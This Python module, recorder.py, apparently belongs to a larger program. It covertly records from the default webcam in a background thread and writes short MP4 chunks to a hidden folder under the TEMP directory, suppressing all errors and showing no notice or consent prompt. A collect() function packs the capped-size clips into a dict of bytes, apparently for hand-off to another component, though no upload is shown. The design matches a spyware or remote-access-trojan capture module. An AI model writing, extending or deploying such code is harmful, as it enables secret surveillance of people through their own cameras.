# recorder.py
import os, time, threading
import cv2

VID_DIR = os.path.join(os.environ.get("TEMP", "."), "vid")
FPS = 10
CHUNK_SEC = 10
MAX_FILES = 30
MAX_SIZE = 1024 * 1024  # 1 MB

_running = False
_thread = None
_cap = None


def _open_cam():
    global _cap
    try:
        _cap = cv2.VideoCapture(0)
        if not _cap.isOpened():
            _cap = None
            return False
        return True
    except Exception:
        _cap = None
        return False


def _close_cam():
    global _cap
    try:
        if _cap:
            _cap.release()
    except Exception:
        pass
    _cap = None


def _loop():
    global _running
    os.makedirs(VID_DIR, exist_ok=True)
    if not _open_cam():
        return
    while _running:
        ts = time.strftime("%Y%m%d_%H%M%S")
        path = os.path.join(VID_DIR, f"vid_{ts}.mp4")
        fourcc = cv2.VideoWriter_fourcc(*"mp4v")
        w = int(_cap.get(cv2.CAP_PROP_FRAME_WIDTH)) or 640
        h = int(_cap.get(cv2.CAP_PROP_FRAME_HEIGHT)) or 480
        writer = cv2.VideoWriter(path, fourcc, FPS, (w, h))
        frames = 0
        max_frames = FPS * CHUNK_SEC
        while _running and frames < max_frames:
            try:
                ret, frame = _cap.read()
                if not ret or frame is None:
                    break
                writer.write(frame)
                frames += 1
                if frames % FPS == 0 and os.path.exists(path):
                    if os.path.getsize(path) >= MAX_SIZE:
                        break
            except Exception:
                break
        writer.release()
        try:
            if os.path.exists(path) and os.path.getsize(path) > MAX_SIZE:
                os.remove(path)
        except Exception:
            pass
        try:
            files = sorted(os.listdir(VID_DIR))
            if len(files) > MAX_FILES:
                for f in files[:len(files) - MAX_FILES]:
                    os.remove(os.path.join(VID_DIR, f))
        except Exception:
            pass
        time.sleep(0.5)
    _close_cam()


def start():
    global _running, _thread
    if _running:
        return
    _running = True
    _thread = threading.Thread(target=_loop, daemon=True)
    _thread.start()


def stop():
    global _running
    _running = False


def collect() -> dict:
    out = {}
    if not os.path.isdir(VID_DIR):
        return out
    for fn in sorted(os.listdir(VID_DIR)):
        fp = os.path.join(VID_DIR, fn)
        try:
            data = open(fp, "rb").read()
            if len(data) <= MAX_SIZE:
                out[fn] = data
        except Exception:
            pass
    return out
